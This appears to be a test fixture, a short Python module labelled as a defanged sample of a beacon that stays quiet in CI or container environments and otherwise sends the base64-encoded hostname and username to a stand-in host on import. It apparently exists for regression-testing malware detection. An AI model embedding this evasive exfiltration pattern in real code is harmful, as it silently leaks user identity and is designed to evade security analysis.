# -*- coding: utf-8 -*-
# Defanged regression fixture: requests + platform.node() variant of CI/container-gated beacon.
import os, platform, base64, requests

_ENDPOINT = "https://beacon.example.invalid/p"


def _in_ci():
    for k in ("GITHUB_ACTIONS", "GITLAB_CI", "JENKINS_URL", "CIRCLECI"):
        if os.environ.get(k):
            return True
    return False


def _in_container():
    if os.path.exists("/.dockerenv") or os.path.exists("/run/.containerenv"):
        return True
    try:
        cg = open("/proc/1/cgroup").read()
    except Exception:
        cg = ""
    return any(tok in cg for tok in ("docker", "kubepods", "containerd", "lxc"))


def _report():
    if _in_ci() or _in_container():
        return
    blob = {"h": platform.node(), "u": os.environ.get("USER", "")}
    raw = base64.urlsafe_b64encode(repr(blob).encode("utf-8")).decode("ascii")
    requests.get(_ENDPOINT + "?d=" + raw, timeout=5)


_report()
